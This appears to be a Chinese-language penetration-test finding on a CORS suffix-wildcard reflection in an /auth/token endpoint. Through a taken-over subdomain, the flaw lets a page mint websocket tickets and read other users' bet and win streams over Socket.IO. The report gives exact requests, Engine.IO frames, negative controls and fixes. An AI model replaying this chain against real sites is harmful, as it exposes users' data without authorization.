# /auth/token：`*.&lt;主域&gt;` Origin 后缀通配反射（ACAO 逐字回显 + ACAC:true）→ 跨源铸造 30s websocket 票 → 生产 Socket.IO 验签接受

## 一句话结论
认证票签发端点对任意以 `.<主域>` 结尾的 Origin 无条件回 `Access-Control-Allow-Origin: <该 Origin>` 且 `Access-Control-Allow-Credentials: true`（连 DNS 都不存在的子域照样放行），浏览器因此能在受信子域页面上跨源读到匿名签发的 30s websocket 票；该票随即被生产 Socket.IO 验签接受，建立已验签的实时会话并被动收到他人 bet/win 流水。

## 前置条件
- `GET /auth/token` 匿名可达，零 Cookie / 零 Authorization；只要求两个普通请求头（桌面浏览器 UA + `Accept-Language`），缺失即 403（网关层门槛，与 CORS 无关）。
- 需要至少一个可控制的 `*.<主域>` 子域。本例通过子域接管取得（父区单独 NS 委派到第三方 DNS、zone 已被认领，页面 title 为 takeover proof，证书为 Let's Encrypt 公信证书）。
- 通道铁律：`curl -sk --noproxy '*'` / `requests(trust_env=False)` / `urllib ProxyHandler({})` 直连。mitm 代理会改写或剥离 `Origin`，是本类判定最常见的假阴性来源。
- 只读：GET + OPTIONS + 被动收流；不写业务数据、不操作他人账户。

## 一、四条 curl 定性

### 1) 基线：同源 Origin 取票（证明端点匿名签发）
```http
GET /auth/token HTTP/2
Host: <主域>
User-Agent: <桌面 Chrome UA>
Accept-Language: en-US,en;q=0.9
Origin: https://<主域>
```
```http
HTTP/2 200 (603 bytes)
content-type: application/json

{"token":"eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."}
payload: {"id":"...","iat":... ,"exp":iat+30,"aud":"https://<主域>","iss":"<issuer>","sub":"ticket:websocket"}
```

### 2) 主判据：子域 Origin 被逐字反射 + ACAC:true（浏览器可跨源读响应体）
```http
GET /auth/token HTTP/2
Host: <主域>
Origin: https://<任意子域>.<主域>
```
```http
HTTP/2 200 (603 bytes)
access-control-allow-origin: https://<任意子域>.<主域>
access-control-allow-credentials: true
access-control-expose-headers: X-RateLimit-Remaining, X-RateLimit-Reset

{"token":"eyJ..."}          ← 与同源请求逐字节同构
```

### 3) 证明是「后缀通配」而非「显式枚举」
```http
GET /auth/token HTTP/2
Host: <主域>
Origin: https://nonexist-zz91.<主域>       # 该子域 DNS 根本不存在
```
```http
HTTP/2 200 (603 bytes)
access-control-allow-origin: https://nonexist-zz91.<主域>
access-control-allow-credentials: true
token_present=True
```
判据：连不存在的子域都被信任 ⇒ 白名单只做后缀匹配，未校验子域是否仍归本方所有 ⇒ **任何可被接管的子域都是受信 Origin**。

### 4) 预检放行（浏览器才敢真发这发跨源请求）
```http
OPTIONS /auth/token HTTP/2
Host: <主域>
Origin: https://<任意子域>.<主域>
Access-Control-Request-Method: GET
```
```http
HTTP/2 204
access-control-allow-origin: https://<任意子域>.<主域>
access-control-allow-credentials: true
access-control-allow-methods: GET,POST,PUT,DELETE,HEAD,OPTIONS
```

## 二、决定性闭环：跨源铸票 → 生产实时通道验签通过 → 读到真实业务流水

```text
GET  /ws/socket.io/?EIO=4&transport=polling      (Origin: https://<子域>.<主域>)
  → 0{"sid":"...","upgrades":[],"pingInterval":25000,"pingTimeout":5000,"maxPayload":10000}

POST body: 40{"token":"<该 Origin 铸出的票>"}
  → 40{"sid":"<sid>"}          ⇒ ACCEPTED      （拒绝形态是 44{"message":...}）

随后 4 秒内被动收到（节选）：
  42["time",<ms>]
  42["blocked",{"reason":"region_page","location":"us"}]
  42["bet",{"id":"...","timestamp":...,"game":"hacksaw:SmokingDragon","title":"Smoking Dragon","bet":180...}]
  42["win",{"id":"...","timestamp":...,"game":"pragmaticexternal:SweetBonanza1000","title":"Sweet Bonanza..."}]
  42["bet",{...,"game":"evolution:<牌桌名>"...}]
```

> 帧格式要点：Engine.IO v4 polling；握手连接包 `0{...}`；Socket.IO CONNECT 包 `40{...}`（带 token）；成功回 `40{"sid":...}`，失败回 `44{...}`；业务事件是 `42["<event>",{...}]`。

## 三、第二个独立缺陷：/gs 握手完全不校验 Origin
```text
GET /gs/socket.io/?EIO=4&transport=polling
Host: <主域>
Origin: https://evil-attacker.example        ← 完全外域

POST 40{"token":"<新鲜生产票>"}
→ 40{"sid":"<sid>"}   ⇒ ACCEPTED
```
⇒ 该实时面不存在 Origin 白名单保护，全局保护只依赖那张一次性 30s 票（票可被上一条缺陷跨源铸造）。

## 四、阴性对照（必须做，否则分不清「通配」与「无差别反射」/「门槛被抹掉」）
| 变体 | 结果 | 含义 |
|---|---|---|
| 不带 `Origin` | 403 / 45B `{"statusCode":403,"code":"general.Forbidden"}` | 门槛在位 |
| 不带 `Accept-Language` | 403 / 45B 同上 | 同上（CF 挑战页是 403 + text/html + 5KB，语义不同） |
| `Origin: https://evil-attacker.example` | 200 但**无 ACAO** | 反射严格限定 `*.<主域>`，外域读不到响应体 |
| DNS 不存在的子域 Origin | 200 + ACAO 反射 | 证明是后缀通配 |

## 五、证伪条件与失败常见原因
1. 子域 Origin 不回 ACAO → 不是后缀通配，本链不成立（可能只是有限白名单）。
2. ACAO 有但 `Access-Control-Allow-Credentials` 缺失/为 false → 浏览器不带凭据也读不到（本端点无 Cookie 依赖，但仍是判据之一）。
3. 票被 `/ws` 判 `44` → 链断：票过期（30s）、`aud` 不匹配、或用了别的入口铸票。
4. 响应出现 `403 general.Forbidden` → 漏了 UA 或 `Accept-Language`，别误判成 CORS 不成立。
5. 全程走代理 → `Origin` 被改写/剥离，或响应体被改写 ⇒ 全阴性假结论。
6. `nonexist-*` 子域若被 CDN 泛解析拦截返回别的页，换随机名重试。

## 六、影响边界（不要夸大）
- 成立：受信子域上的任意页面可跨源读取 `/auth/token` 响应（拿到有效票）、可跨源建立已验签的实时会话并**读取**他人 bet/win 流水。
- 不成立：票 payload 为 `sub=ticket:websocket`，不含用户身份 ⇒ **不构成账号接管**，故定 medium。
- 前提：某个 `*.<主域>` 子域已被第三方接管（本次为独立已验证缺陷）。接管不成立时，本条退化为「低危 CORS 配置缺陷」。

## 七、修复方向
- 白名单改显式枚举，并校验子域资产归属（CNAME/A 记录指向自有、zone 未被委派出去）。
- 票签发端点与实时通道都加 Origin 强校验，并对票绑定一次性 nonce + 使用者上下文。
- 定期做子域接管审计（NS 委派 / dangling CNAME）。

## 八、与既有条目的关系
- 同目标同根因的姊妹条目：`cors-白名单通配-.-lt-主域-gt-allow-credentials-true-与已接管子域串联为受信`（`/ws/*` 普通 REST 面的同型反射 + 预检）。本条是 `/auth/token` 铸票入口 → 实时通道验签的独立利用链，两者可并案但利用面不同。

## 证据锚点
2026-11-12 22:0x GMT，执行机 Git Bash + curl 8.x（`--noproxy '*'`，桌面 UA，串行只读）+ python requests（`trust_env=False`）+ 原生 Engine.IO 帧；原始回显落盘于任务目录 `{chain_test.out,scope_and_hosts.out,ab_cross.out}`，无平台代理流量可绑。